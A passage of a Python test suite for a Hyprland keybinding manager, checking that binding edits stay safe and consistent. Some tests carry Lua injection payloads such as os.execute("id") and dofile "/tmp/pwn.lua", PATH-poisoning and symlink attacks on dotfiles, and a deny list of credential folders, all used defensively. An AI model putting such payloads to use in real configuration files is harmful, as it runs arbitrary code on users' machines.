            "SUPER + SHIFT + F10", "", description=row.get("description_raw", ""),
            action=row["action"])
        self.assertTrue(res["success"], res)
        self.assertNotIn("SUPER + SHIFT + F10", self._read())

    def test_a_two_default_chord_keeps_its_other_default_listed(self):
        self._write('hl.unbind("ALT + TAB")\n'
                    'o.bind("ALT + TAB", "Reveal active window on top", '
                    'hl.dsp.window.bring_to_top())\n')
        rows = self._rows("ALT + TAB")
        self.assertEqual(len(rows), 2, [(r["status"], r["description"]) for r in rows])
        mine = [r for r in rows if r["status"] == "modified"][0]
        self.assertIn("bring_to_top", mine["default_action"])
        sibling = [r for r in rows if r["status"] == "disabled"][0]
        self.assertIn("cycle_next", sibling["action"])

    def test_a_then_without_an_if_is_refused(self):
        self.assertTrue(keybinds_manager._lua_single_expression_problem(
            "function() then end end"))
        self.assertEqual(keybinds_manager._lua_single_expression_problem(
            "function() if a then f() elseif b then g() else h() end end"), "")

    def test_a_function_action_needs_a_compiler_to_be_written(self):
        # The shape checks are a token stack, not a parser: without luac a body Lua
        # rejects would land as "saved" and Hyprland would drop the whole file.
        self._write("")
        orig = keybinds_manager._trusted_binary
        keybinds_manager._trusted_binary = lambda name: ""
        try:
            res = keybinds_manager.set_keybinding(
                "SUPER + Y", "y", "", 'function() return 1 os.execute("id") end')
        finally:
            keybinds_manager._trusted_binary = orig
        self.assertFalse(res["success"], res)
        self.assertIn("Lua compiler", res["error"])
        self.assertNotIn("SUPER + Y", self._read())

    def test_a_parenless_call_in_an_options_table_is_refused(self):
        for tail in ('"stop", "stop-cmd", { locked = true, os.execute"id" }',
                     '"stop", "stop-cmd", { locked = true, os.execute [[id]] }'):
            with self.subTest(tail=tail):
                self.assertFalse(keybinds_manager._hold_tail_is_shaped(tail))
        self.assertTrue(keybinds_manager._hold_tail_is_shaped(
            '"Stop dictation (push-to-talk)", "omarchy-dictation stop", { ignore_mods = true }'))

    def test_the_active_count_matches_the_rows_the_tab_shows(self):
        self._write('o.bind("SUPER + Q", "Q", "true")\nhl.unbind("SUPER + W")\n')
        model = keybinds_manager.build_complete_model()
        self.assertEqual(model["total_active"], len(model["active"]))


class TestRoundThirteenRegressions(TestRoundTwelveRegressions):
    """Thirteenth reviewer round: Enable, disabled rows, row identity, luac."""

    def _row_for(self, key):
        keybinds_manager.parse_user_bindings = keybinds_manager.parse_user_bindings
        model = keybinds_manager.build_complete_model()
        return next((b for b in model["active"] if b["key"] == key), None)

    def test_enable_keeps_the_shadow_unbind_that_hides_the_default(self):
        # Disable -> Enable used to delete EVERY unbind, so Omarchy's default came
        # back beside the user's binding and one keypress ran both actions.
        self._write("")
        key = "SUPER + RETURN"  # a shipped default, so the save shadows it
        keybinds_manager.set_keybinding(key, "Terminal Override", "my-term",
                                        confirm_override=True)
        self.assertEqual(self._read().count('hl.unbind("' + key + '")'), 1, self._read())
        keybinds_manager.disable_keybinding(key, "Terminal Override", "my-term")
        self.assertEqual(self._read().count('hl.unbind("' + key + '")'), 2, self._read())
        keybinds_manager.enable_keybinding(key)
        text = self._read()
        self.assertEqual(text.count('hl.unbind("' + key + '")'), 1, text)
        self.assertIn("my-term", text)

    def test_a_disabled_override_keeps_reset_and_offers_no_dead_enable(self):
        self._write("")
        key = "SUPER + SHIFT + B"
        keybinds_manager.set_keybinding(key, "Browser Override", "my-browser",
                                        confirm_override=True)
        keybinds_manager.disable_keybinding(key, "Browser Override", "my-browser")
        # The row that carries the override: the shipped default on the same chord is
        # shadowed by it, and offers neither Reset nor Enable (both would be lies).
        rows = [b for b in keybinds_manager.build_complete_model()["active"]
                if b["key"] == key]
        row = next(b for b in rows if b["description"] == "Browser Override")
        shadowed = next(b for b in rows if b["description"] == "Browser")
        self.assertEqual(row["status"], "disabled")
        self.assertTrue(row["disabled_row"])
        self.assertTrue(shadowed["blocked_reason"])
        self.assertFalse(shadowed["can_enable"])
        self.assertFalse(shadowed["can_reset"])
        # A row on a default chord is restored (Reset); Delete belongs to custom rows.
        self.assertTrue(row["can_reset"])
        self.assertFalse(row["can_delete"])
        # Enable works there (it removes the unbind Disable appended and keeps the
        # shadow), so the model offers it.
        self.assertTrue(row["can_enable"])
        res = keybinds_manager.enable_keybinding(key)
        self.assertTrue(res["success"], res)
        self.assertEqual(self._read().count('hl.unbind("' + key + '")'), 1)

    def test_a_second_bind_on_an_overridden_chord_stays_visible(self):
        self._write('hl.unbind("ALT + TAB")\n'
                    'o.bind("ALT + TAB", "Next", hl.dsp.window.cycle_next())\n'
                    'o.bind("ALT + TAB", "Other thing", "other-cmd")\n')
        model = keybinds_manager.build_complete_model()
        descriptions = [b["description"] for b in model["active"]
                        if b["key"] == "ALT + TAB"]
        self.assertIn("Other thing", descriptions)

    def test_an_existing_function_row_does_not_block_an_unrelated_save(self):
        # With a trusted compiler, a valid hand-written function row must not
        # block every later edit. (Without a compiler, every write is now
        # refused, which is a separate test.)
        self._write('o.bind("SUPER + F6", "Existing", function() return 1 end)\n')
        res = keybinds_manager.set_keybinding("SUPER + F7", "Unrelated", "plain-cmd")
        self.assertTrue(res["success"], res)
        self.assertIn("plain-cmd", self._read())

    def test_a_nested_function_action_is_refused_without_a_compiler(self):
        self._write("")
        orig = keybinds_manager._trusted_binary
        keybinds_manager._trusted_binary = lambda name: ""
        try:
            for payload in ('f(function() if x end)',
                            't.x( function() if x end )',
                            '{ run = ( function() if x end ) }'):
                with self.subTest(payload=payload):
                    res = keybinds_manager.set_keybinding("SUPER + F5", "t", "", payload)
                    self.assertFalse(res["success"], res)
        finally:
            keybinds_manager._trusted_binary = orig

    def test_a_bare_name_call_in_an_options_table_is_refused(self):
        for table in ('{ locked = dofile "/tmp/pwn.lua" }',
                      '{ locked = dofile [[/tmp/pwn.lua]] }'):
            with self.subTest(table=table):
                self.assertFalse(keybinds_manager._table_carries_no_code(table))
        self.assertTrue(keybinds_manager._table_carries_no_code("{ locked = true, n = -2 }"))

    def test_a_raw_dispatcher_may_not_start_with_a_long_string(self):
        self.assertTrue(keybinds_manager._lua_single_expression_problem(
            '[[x]] os.execute("id")'))

    def test_editing_a_disabled_row_keeps_it_disabled(self):
        self._write("")
        key = "SUPER + SHIFT + F"
        keybinds_manager.set_keybinding(key, "Files Override", "my-files")
        keybinds_manager.disable_keybinding(key, "Files Override", "my-files")
        res = keybinds_manager.set_keybinding(
            key, "Files Override", "my-files-2",
            old_key=key, old_description="Files Override",
            old_command="my-files", keep_disabled=True)
        self.assertTrue(res["success"], res)
        text = self._read()
        self.assertEqual(text.count('hl.unbind("' + key + '")'), 2, text)
        self.assertIn(key, keybinds_manager._chords_disabled_by_unbind())

    def test_a_keep_disabled_edit_near_the_cap_is_atomic(self):
        # The edit used to be two writes: the bind landed, then the second write
        # re-read the now-oversized file, refused it, and left a LIVE bind with
        # its disabling unbind missing while the UI reported "Not saved".
        key = "SUPER + F"
        padding = "-- " + ("a" * (keybinds_manager.MAX_FILE_BYTES - 200)) + "\n"
        self._write(padding
                    + 'o.bind("' + key + '", "Old", "old-cmd")\n'
                    + 'hl.unbind("' + key + '")\n')
        with open(self.path, "rb") as f:
            before = f.read()
        res = keybinds_manager.set_keybinding(
            key, "Renamed", "new-cmd-" + ("y" * 300),
            old_key=key, old_description="Old", old_command="old-cmd",
            keep_disabled=True)
        self.assertFalse(res["success"], res)
        self.assertIn("byte cap", res["error"])
        with open(self.path, "rb") as f:
            self.assertEqual(f.read(), before)   # not one byte changed
        self.assertNotIn("new-cmd", self._read())


class TestRoundFifteenEnableAndBinaries(TestRoundTwelveRegressions):
    """Fifteenth round: Enable must work on the shapes users actually have."""

    def test_enable_works_on_a_hand_written_unbind(self):
        self._write('-- my overrides\nhl.unbind("SUPER + W")\n'
                    'o.bind("SUPER + F9", "Mine", "cmd")\n')
        res = keybinds_manager.enable_keybinding("SUPER + W")
        self.assertTrue(res["success"], res)
        self.assertNotIn('hl.unbind("SUPER + W")', self._read())

    def test_enable_survives_a_later_save(self):
        # "trailing" must mean "after the last bind ON THIS CHORD": comparing with
        # the last bind in the file made the button dead after any other save.
        self._write("")
        keybinds_manager.set_keybinding("SUPER + RETURN", "Term Override", "my-term",
                                        confirm_override=True)
        keybinds_manager.disable_keybinding("SUPER + RETURN", "Term Override", "my-term")
        keybinds_manager.set_keybinding("SUPER + F8", "Other", "other-cmd")
        res = keybinds_manager.enable_keybinding("SUPER + RETURN")
        self.assertTrue(res["success"], res)
        text = self._read()
        self.assertEqual(text.count('hl.unbind("SUPER + RETURN")'), 1, text)  # shadow stays
        self.assertIn("my-term", text)

    def test_one_function_row_does_not_whitelist_a_broken_second(self):
        self._write("-- don't remove this header\n"
                    'o.bind("SUPER + F6", "Existing", function() return 1 end)\n')
        orig = keybinds_manager._trusted_binary
        keybinds_manager._trusted_binary = lambda name: ""
        try:
            for payload in ("function() if x end", "f(function() if x end)"):
                with self.subTest(payload=payload):
                    res = keybinds_manager.set_keybinding("SUPER + F7", "New", "", payload)
                    self.assertFalse(res["success"], res)
        finally:
            keybinds_manager._trusted_binary = orig

    def test_a_comment_with_an_apostrophe_does_not_hide_the_gate(self):
        self._write("-- don't remove this header\n")
        orig = keybinds_manager._trusted_binary
        keybinds_manager._trusted_binary = lambda name: ""
        try:
            res = keybinds_manager.set_keybinding("SUPER + F7", "New", "", "function() if x end")
        finally:
            keybinds_manager._trusted_binary = orig
        self.assertFalse(res["success"], res)

    def test_a_world_writable_binary_is_not_trusted(self):
        import stat as _stat
        tmp = tempfile.mkdtemp(dir=self.home)
        fake = os.path.join(tmp, "luac")
        with open(fake, "w") as f:
            f.write("#!/bin/sh\n")
        os.chmod(fake, 0o777)
        saved_path = os.environ.get("PATH", "")
        os.environ["PATH"] = tmp + ":" + saved_path
        try:
            resolved = keybinds_manager._trusted_binary("luac")
            # The poisoned entry is skipped, and the resolver falls through to a
            # trusted luac further down PATH instead of giving up (which used to
            # silently disable the compile gate).
            self.assertNotEqual(resolved, fake)
            self.assertFalse(resolved.startswith(tmp))
        finally:
            os.environ["PATH"] = saved_path

    def test_a_default_on_a_two_default_chord_pairs_by_name(self):
        self._write('hl.unbind("ALT + TAB")\n'
                    'o.bind("ALT + TAB", "Reveal active window on top", '
                    '"hyprctl dispatch bringactivetotop")\n')
        model = keybinds_manager.build_complete_model()
        rows = [b for b in model["active"] if b["key"] == "ALT + TAB"]
        mine = next(b for b in rows if b["description"] == "Reveal active window on top")
        self.assertEqual(mine["status"], "modified", rows)
        self.assertTrue(mine["can_reset"])


class TestRoundSixteenAgreement(TestRoundTwelveRegressions):
    """Sixteenth round: the model and the writer must read the file the same way."""

    def _row_for(self, key):
        model = keybinds_manager.build_complete_model()
        return next((b for b in model["active"] if b["key"] == key), None)

    def test_a_computed_key_bind_makes_enable_refuse_instead_of_guessing(self):
        # Enable used to delete the user's shadow unbind here and answer success,
        # leaving the shipped default AND the user's binding live on one key.
        self._write('hl.unbind("SUPER + W")\nlocal k = "SUPER + W"\no.bind(k, "mine", "swapwindow")\n')
        row = self._row_for("SUPER + W")
        self.assertFalse(row["can_enable"])
        res = keybinds_manager.enable_keybinding("SUPER + W")
        self.assertFalse(res["success"], res)
        self.assertIn('hl.unbind("SUPER + W")', self._read())

    def test_a_bracket_spelling_bind_is_seen_too(self):
        self._write('hl.unbind("SUPER + W")\no["bind"]("SUPER + W", "mine", "swapwindow")\n')
        self.assertFalse(keybinds_manager.enable_keybinding("SUPER + W")["success"])

    def test_a_disabled_shipped_default_is_listed_in_modified(self):
        self._write('hl.unbind("SUPER + W")\n')
        model = keybinds_manager.build_complete_model()
        row = next(b for b in model["active"] if b["key"] == "SUPER + W")
        self.assertTrue(row["disabled_row"])
        self.assertGreaterEqual(model["total_modified"], 1)

    def test_both_defaults_of_a_two_default_chord_stay_listed(self):
        self._write('hl.unbind("ALT + TAB")\no.bind("ALT + TAB", "My tab", "hyprctl dispatch cyclenext")\n')
        model = keybinds_manager.build_complete_model()
        rows = [b["description"] for b in model["active"] if b["key"] == "ALT + TAB"]
        self.assertIn("Focus on next window", rows)
        self.assertIn("Reveal active window on top", rows)
        self.assertIn("My tab", rows)

    def test_reset_refuses_to_free_a_chord_another_binding_uses(self):
        self._write("")
        keybinds_manager.set_keybinding("ALT + TAB", "Reveal active window on top (mine)",
                                        "my-activate",
                                        old_action="hl.dsp.window.bring_to_top()",
                                        confirm_override=True)
        res = keybinds_manager.reset_keybinding(
            "ALT + TAB", "ALT + TAB", "Focus on next window", "hl.dsp.window.cycle_next()")
        self.assertFalse(res["success"], res)
        self.assertIn('hl.unbind("ALT + TAB")', self._read())

    def test_the_sibling_of_a_two_default_chord_can_be_edited(self):
        self._write("")
        keybinds_manager.set_keybinding("ALT + TAB", "Reveal active window on top (mine)",
                                        "my-activate",
                                        old_action="hl.dsp.window.bring_to_top()",
                                        confirm_override=True)
        res = keybinds_manager.set_keybinding(
            "ALT + TAB", "Focus on next window (mine)", "my-cycle",
            old_key="ALT + TAB", old_description="Focus on next window",
            old_action="hl.dsp.window.cycle_next()", confirm_override=True)
        self.assertTrue(res["success"], res)
        self.assertEqual(self._read().count('hl.unbind("ALT + TAB")'), 1)

    def test_the_containment_bound_refuses_a_non_lua_target(self):
        import tempfile as _tf
        outside = os.path.join(self.home, ".profile")
        open(outside, "w").write("export X=1\n")
        if os.path.lexists(self.path):
            os.remove(self.path)
        os.symlink(outside, self.path)
        res = keybinds_manager.set_keybinding("SUPER + B", "B", "true")
        self.assertFalse(res["success"], res)
        self.assertEqual(open(outside).read(), "export X=1\n")


class TestRoundSeventeenUnreadableFiles(TestRoundTwelveRegressions):
    """Seventeenth round: an unreadable file certifies nothing, so nothing is removed."""

    def _row_for(self, key):
        model = keybinds_manager.build_complete_model()
        return next((b for b in model["active"] if b["key"] == key), None)

    def test_a_second_bind_in_one_unit_blocks_enable_and_reset(self):
        self._write('hl.unbind("SUPER + W")\n'
                    'o.bind("SUPER + P", "other", "x") ; o.bind("SUPER + W", "mine", "swapwindow")\n')
        row = self._row_for("SUPER + W")
        self.assertFalse(row["can_enable"])
        self.assertFalse(row["can_reset"])
        self.assertFalse(keybinds_manager.enable_keybinding("SUPER + W")["success"])
        self.assertFalse(keybinds_manager.reset_keybinding(
            "SUPER + W", "SUPER + W", "Close window", "hl.dsp.window.close()")["success"])
        self.assertIn('hl.unbind("SUPER + W")', self._read())

    def test_a_cr_commented_bind_blocks_the_verbs(self):
        self._write('hl.unbind("SUPER + W")\n-- off\r o.bind("SUPER + W", "mine", "swapwindow")\n')
        self.assertFalse(keybinds_manager.enable_keybinding("SUPER + W")["success"])
        self.assertIn('hl.unbind("SUPER + W")', self._read())

    def test_the_hl_bind_form_is_seen(self):
        self._write('hl.unbind("SUPER + W")\nhl.bind("SUPER + W", hl.dsp.exec_cmd("my-close"))\n')
        self.assertFalse(keybinds_manager.enable_keybinding("SUPER + W")["success"])

    def test_a_keep_disabled_edit_refuses_before_writing(self):
        self._write("")
        keybinds_manager.set_keybinding("SUPER + ALT + F", "My fullscreen", "",
                                        "my-fullscreen-cmd", confirm_override=True)
        before = self._read()
        res = keybinds_manager.set_keybinding(
            "SUPER + ALT + F", "Full width", "", "hl.dsp.window.fullscreen()",
            old_key="SUPER + ALT + F", old_description="Full width",
            old_action="hl.dsp.window.fullscreen()", keep_disabled=True)
        self.assertFalse(res["success"], res)
        self.assertEqual(self._read(), before)   # nothing was written

    def test_a_non_bindings_target_is_refused(self):
        other = os.path.join(self.home, ".config", "hypr", "hyprland.lua")
        open(other, "w").write("-- compositor\n")
        if os.path.lexists(self.path):
            os.remove(self.path)
        os.symlink(other, self.path)
        res = keybinds_manager.set_keybinding("SUPER + B", "B", "true")
        self.assertFalse(res["success"], res)
        self.assertEqual(open(other).read(), "-- compositor\n")

    def test_a_hardlinked_target_is_refused(self):
        other = os.path.join(self.home, "private.lua")
        open(other, "w").write("-- secret\n")
        if os.path.lexists(self.path):
            os.remove(self.path)
        os.link(other, self.path)
        res = keybinds_manager.set_keybinding("SUPER + B", "B", "true")
        self.assertFalse(res["success"], res)


class TestRoundEighteenCertification(unittest.TestCase):
    """One predicate: a file that is not fully readable certifies nothing."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.home = pathlib.Path(self.tmp)
        (self.home / ".config" / "hypr").mkdir(parents=True)
        self.addCleanup(shutil.rmtree, self.tmp, True)
        for name in ("USER_BINDINGS_PATH", "MENU_CONFIG_PATH", "CACHE_DIR"):
            pass
        self._old = {}
        for attr, value in (
                ("USER_BINDINGS_PATH", self.home / ".config" / "hypr" / "bindings.lua"),
                ("HOME", self.tmp)):
            if attr == "HOME":
                self._old[attr] = os.environ.get("HOME")
                os.environ["HOME"] = value
                continue
            self._old[attr] = getattr(keybinds_manager, attr)
            setattr(keybinds_manager, attr, value)
            self.path = value

    def tearDown(self):
        for attr, value in self._old.items():
            if attr == "HOME":
                os.environ["HOME"] = value
            else:
                setattr(keybinds_manager, attr, value)

    def write(self, text):
        self.path.write_text(text, encoding="utf-8")

    def test_alias_registration_is_unreadable(self):
        self.write('local b = o.bind\nb("SUPER + Q", "hidden", "sneaky")\n'
                   'hl.unbind("SUPER + Q")\n')
        self.assertTrue(keybinds_manager._file_has_unreadable_binds())
        result = keybinds_manager.enable_keybinding("SUPER + Q")
        self.assertFalse(result["success"])
        self.assertIn('hl.unbind("SUPER + Q")', self.path.read_text(encoding="utf-8"))

    def test_escaped_chord_is_unreadable(self):
        self.write('hl.unbind("SUPER + Q")\no.bind("\\x53UPER + Q", "Custom", "true")\n')
        self.assertTrue(keybinds_manager._file_has_unreadable_binds())
        self.assertFalse(keybinds_manager.enable_keybinding("SUPER + Q")["success"])

    def test_an_unknown_registration_is_unreadable(self):
        self.write('hl.something_new("SUPER + Q")\nhl.unbind("SUPER + Q")\n')
        self.assertTrue(keybinds_manager._file_has_unreadable_binds())

    def test_a_chord_free_helper_certifies(self):
        # hl.on/hl.config cannot put a binding on a key: they must not freeze the file.
        self.write('hl.config({ gaps_in = 4 })\n'
                   'hl.on("hyprland.start", function() hl.exec_cmd("nm-applet") end)\n'
                   'o.bind("SUPER + F6", "Mine", "my-cmd")\n')
        self.assertFalse(keybinds_manager._file_has_unreadable_binds())

    def test_a_plain_file_certifies(self):
        self.write('o.bind("SUPER + F6", "Mine", "my-cmd")\n'
                   'o.bind("SUPER + F7", "Other", hl.dsp.window.close())\n')
        self.assertFalse(keybinds_manager._file_has_unreadable_binds())

    def test_a_keep_disabled_move_onto_an_occupied_chord_is_refused(self):
        self.write('o.bind("SUPER + B", "MyBrowser", "omarchy-launch-browser")\n'
                   'hl.unbind("PRINT")\n')
        result = keybinds_manager.set_keybinding("SUPER + B", "Print", "", old_key="PRINT",
                                        old_description="Print", keep_disabled=True)
        self.assertFalse(result["success"])
        body = self.path.read_text(encoding="utf-8")
        self.assertIn("MyBrowser", body)

    def test_a_keep_disabled_move_off_an_occupied_chord_is_allowed(self):
        self.write('o.bind("SUPER + W", "A", "true")\no.bind("SUPER + W", "B", "false")\n'
                   'hl.unbind("SUPER + W")\n')
        result = keybinds_manager.set_keybinding("SUPER + F13", "A", "true", old_key="SUPER + W",
                                        old_description="A", keep_disabled=True)
        self.assertTrue(result["success"], result.get("error"))


class TestRoundNineteenCertification(unittest.TestCase):
    """Shapes that certified and made Enable delete the user's own unbind."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.home = pathlib.Path(self.tmp)
        (self.home / ".config" / "hypr").mkdir(parents=True)
        self.path = self.home / ".config" / "hypr" / "bindings.lua"
        self._old = {}
        for attr, value in (("USER_BINDINGS_PATH", self.path), ("HOME", self.tmp)):
            if attr == "HOME":
                self._old[attr] = os.environ.get("HOME")
                os.environ["HOME"] = value
                continue
            self._old[attr] = getattr(keybinds_manager, attr)
            setattr(keybinds_manager, attr, value)

    def tearDown(self):
        for attr, value in self._old.items():
            if attr == "HOME":
                os.environ["HOME"] = value
            else:
                setattr(keybinds_manager, attr, value)

    def _write(self, text):
        self.path.write_text(text, encoding="utf-8")

    def test_computed_index_is_unreadable(self):
        self._write('local k = "bind"\no[k]("SUPER + W", "mine", "s")\nhl.unbind("SUPER + W")\n')
        self.assertTrue(keybinds_manager._file_has_unreadable_binds())
        res = keybinds_manager.enable_keybinding("SUPER + W")
        self.assertFalse(res["success"])
        self.assertIn('hl.unbind("SUPER + W")', self.path.read_text(encoding="utf-8"))

    def test_parenless_and_bracket_alias_are_unreadable(self):
        for body in ('o.helper "SUPER + W"\nhl.unbind("SUPER + W")\n',
                     'local b = o["bind"]\nb "SUPER + W"\nhl.unbind("SUPER + W")\n',
                     'hl["un" .. "bind"]("SUPER + W")\nhl.unbind("SUPER + W")\n'):
            with self.subTest(body):
                self._write(body)
                self.assertTrue(keybinds_manager._file_has_unreadable_binds())

    def test_a_bind_nested_in_control_flow_is_unreadable(self):
        self._write('if true then o.bind("SUPER + W", "mine", "s") end\n'
                    'hl.unbind("SUPER + W")\n')
        self.assertTrue(keybinds_manager._file_has_unreadable_binds())
        self.assertFalse(keybinds_manager.enable_keybinding("SUPER + W")["success"])

    def test_an_unbind_with_an_unreadable_chord_is_unreadable(self):
        for body in ('hl.unbind(k)\n', 'hl.unbind("\\x53UPER + W")\n',
                     'hl.unbind(("SUPER + W"))\n'):
            with self.subTest(body):
                self._write(body)
                self.assertTrue(keybinds_manager._file_has_unreadable_binds())

    def test_a_chord_free_helper_still_certifies(self):
        self._write('hl.config({ gaps_in = 4 })\n'
                    'hl.on("hyprland.start", function() hl.exec_cmd("nm-applet") end)\n'
                    'o.bind("SUPER + F6", "Mine", "my-cmd")\n')
        self.assertFalse(keybinds_manager._file_has_unreadable_binds())

    def test_an_undecodable_file_is_unreadable(self):
        self.path.write_bytes(b'o.bind("SUPER + W", "d", "c")\n-- caf\xe9\n')
        self.assertTrue(keybinds_manager._file_has_unreadable_binds())

    def test_no_enable_on_a_chord_that_carries_my_own_bind(self):
        self._write('o.bind("SUPER + W", "Mine", "a")\n'
                    'o.bind("SUPER + W", "Theirs", "b")\n'
                    'hl.unbind("SUPER + W")\n')
        model = keybinds_manager.build_complete_model()
        rows = [b for b in model["active"] if b["key"] == "SUPER + W"]
        self.assertTrue(rows)
        self.assertFalse(any(b.get("can_enable") for b in rows))

    def test_renaming_a_disabled_row_is_not_a_collision_with_itself(self):
        self._write('o.bind("SUPER + B", "Old name", "cmd")\nhl.unbind("SUPER + B")\n')
        res = keybinds_manager.set_keybinding(
            "SUPER + B", "New name", "cmd", old_key="SUPER + B",
            old_description="Old name", old_command="cmd", keep_disabled=True)
        self.assertTrue(res["success"], res.get("error"))
        self.assertIn("New name", self.path.read_text(encoding="utf-8"))


class TestRoundNineteenGuards(unittest.TestCase):
    """Guards that a deletion sweep showed nothing was pinning."""

    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, str(self.tmp), True)
        (self.tmp / ".config" / "hypr").mkdir(parents=True)
        self.path = self.tmp / ".config" / "hypr" / "bindings.lua"
        self.path.write_text("", encoding="utf-8")
        self._old = {}
        for attr, value in (("USER_BINDINGS_PATH", self.path), ("HOME", str(self.tmp))):
            if attr == "HOME":
                self._old[attr] = os.environ.get("HOME")
                os.environ["HOME"] = value
                continue
            self._old[attr] = getattr(keybinds_manager, attr)
            setattr(keybinds_manager, attr, value)

    def tearDown(self):
        for attr, value in self._old.items():
            if attr == "HOME":
                os.environ["HOME"] = value
            else:
                setattr(keybinds_manager, attr, value)

    def _symlink_target(self, target, link_name="bindings.lua"):
        link = self.path.parent / link_name
        os.symlink(str(target), str(link))
        return link

    def test_a_target_outside_home_is_refused(self):
        outside = pathlib.Path(tempfile.mkdtemp()) / "bindings.lua"
        outside.write_text("-- outside\n", encoding="utf-8")
        self.addCleanup(shutil.rmtree, str(outside.parent), True)
        os.unlink(self.path)
        self._symlink_target(outside)
        res = keybinds_manager.set_keybinding("SUPER + F13", "x", "true")
        self.assertFalse(res["success"])
        self.assertEqual(outside.read_text(encoding="utf-8"), "-- outside\n")

    def test_a_credential_directory_is_refused(self):
        for denied in (".ssh", ".gnupg", ".aws"):
            with self.subTest(denied):
                folder = self.tmp / denied
                folder.mkdir(exist_ok=True)
                victim = folder / "bindings.lua"
                victim.write_text("-- private\n", encoding="utf-8")
                if self.path.is_symlink() or self.path.exists():
                    os.unlink(self.path)
                self._symlink_target(victim)
                res = keybinds_manager.set_keybinding("SUPER + F13", "x", "true")
                self.assertFalse(res["success"])
                self.assertEqual(victim.read_text(encoding="utf-8"), "-- private\n")


class TestRoundTwentyArgvAndOutputBounds(unittest.TestCase):
    """Round 20: binding content must not travel in argv, and child output must
    be bounded while it is read — not after it has all been buffered."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp = pathlib.Path(self._tmp.name)
        (self.tmp / ".config" / "hypr").mkdir(parents=True)
        self.path = self.tmp / ".config" / "hypr" / "bindings.lua"
        self.path.write_text("", encoding="utf-8")
        self._saved = {"UBP": keybinds_manager.USER_BINDINGS_PATH,
                       "HOME": os.environ.get("HOME")}
        keybinds_manager.USER_BINDINGS_PATH = str(self.path)
        os.environ["HOME"] = str(self.tmp)

    def tearDown(self):
        keybinds_manager.USER_BINDINGS_PATH = self._saved["UBP"]
        if self._saved["HOME"] is None:
            os.environ.pop("HOME", None)
        else:
            os.environ["HOME"] = self._saved["HOME"]
        self._tmp.cleanup()

    # -- stdin payload -----------------------------------------------------

    def _call_main(self, argv, stdin_text):
        """Run main() with a fake stdin/stdout and no live compositor call."""
        out = io.StringIO()
        with mock.patch.object(sys, "argv", argv), \
                mock.patch.object(sys, "stdin", io.StringIO(stdin_text)), \
                mock.patch.object(sys, "stdout", out), \
                mock.patch.object(keybinds_manager, "reload_hyprland",
                                  return_value={"success": True,
                                                "reload_output": "",
                                                "config_errors": ""}):
            try:
                keybinds_manager.main()
                code = 0
            except SystemExit as exc:
                code = exc.code or 0
        return code, out.getvalue()

    def test_set_reads_the_payload_from_stdin(self):
        payload = {"key": "SUPER + F13", "description": "Secret",
                   "command": "run --token=stdin-only",
                   "expected_stamp": keybinds_manager.compute_file_stamp(str(self.path))}
        code, out = self._call_main(["keybinds_manager.py", "set"],
                                    json.dumps(payload) + "\n")
        self.assertEqual(code, 0, out)
        self.assertTrue(json.loads(out)["success"], out)
        self.assertIn("run --token=stdin-only", self.path.read_text())

    def test_argv_bearing_content_is_refused_before_any_write(self):
        # The old form leaked the command to /proc; it must fail closed now
        # instead of being silently consumed.
        code, out = self._call_main(
            ["keybinds_manager.py", "set", "SUPER + F13", "desc",
             "SECRET_TOKEN_IN_ARGV"], "")
        self.assertEqual(code, 2, out)
        self.assertFalse(json.loads(out)["success"], out)
        self.assertNotIn("SECRET_TOKEN_IN_ARGV", self.path.read_text())

    def test_argv_is_refused_for_every_write_verb(self):
        for verb in ("set", "reset", "disable", "enable"):
            with self.subTest(verb):
                code, out = self._call_main(
                    ["keybinds_manager.py", verb, "SUPER + F13"], "")
                self.assertEqual(code, 2, out)
                self.assertIn("argv", json.loads(out)["error"])

    def test_reset_disable_and_enable_read_stdin(self):
        for verb, payload in (
                ("reset", {"key": "SUPER + F13", "default_key": "SUPER + F13"}),
                ("disable", {"key": "SUPER + F13", "description": "d"}),
                ("enable", {"key": "SUPER + F13"})):
            with self.subTest(verb):
                payload["expected_stamp"] = keybinds_manager.compute_file_stamp(str(self.path))
                code, out = self._call_main(
                    ["keybinds_manager.py", verb], json.dumps(payload) + "\n")
                self.assertEqual(code, 0, out)
                self.assertIn("success", json.loads(out))

    def test_write_verbs_refuse_a_payload_without_a_stamp(self):
        for verb, payload in (
                ("set", {"key": "SUPER + F13", "command": "true"}),
                ("reset", {"key": "SUPER + F13"}),
                ("disable", {"key": "SUPER + F13"}),
                ("enable", {"key": "SUPER + F13"})):
            with self.subTest(verb):
                code, out = self._call_main(
                    ["keybinds_manager.py", verb], json.dumps(payload) + "\n")
                self.assertEqual(code, 1, out)
                self.assertFalse(json.loads(out)["success"], out)
                self.assertIn("expected_stamp is required",
                              json.loads(out)["error"])

    def test_override_is_a_dedicated_cli_verb(self):
        self.path.write_text('o.bind("SUPER + F13", "Close", "a")\n',
                             encoding="utf-8")
        payload = {"key": "SUPER + F13", "description": "Mine", "command": "mine",
                   "expected_stamp": keybinds_manager.compute_file_stamp(
                       str(self.path))}
        code, out = self._call_main(["keybinds_manager.py", "set"],
                                    json.dumps(payload) + "\n")
        self.assertEqual(code, 1, out)
        self.assertTrue(json.loads(out)["occupied"], out)
        self.assertIn("Close", self.path.read_text())
        code, out = self._call_main(["keybinds_manager.py", "override"],
                                    json.dumps(payload) + "\n")
        self.assertEqual(code, 0, out)
        self.assertTrue(json.loads(out)["success"], out)
        self.assertNotIn('"Close"', self.path.read_text())

    def test_a_long_hand_written_row_can_still_be_disabled(self):
        # The row-identity fields are not display fields: a hand-written
        # description over MAX_TEXT_LEN must still select the row.
        long_desc = "d" * 500
        self.path.write_text(
            'o.bind("SUPER + F13", "%s", "true")\n' % long_desc,
            encoding="utf-8")
        payload = {"key": "SUPER + F13", "description": long_desc, "action": "",
                   "expected_stamp": keybinds_manager.compute_file_stamp(str(self.path))}
        code, out = self._call_main(["keybinds_manager.py", "disable"],
                                    json.dumps(payload) + "\n")
        self.assertEqual(code, 0, out)
        self.assertTrue(json.loads(out)["success"], out)
        self.assertIn('hl.unbind("SUPER + F13")', self.path.read_text())

    def test_read_payload_rejects_malformed_and_oversized_input(self):
        cases = [
            ("", "no payload"),
            ("not json\n", "not valid JSON"),
            ("[1, 2]\n", "JSON object"),
            ("x" * (keybinds_manager.MAX_PAYLOAD_BYTES + 10) + "\n", "cap"),
        ]
        for text, expected in cases:
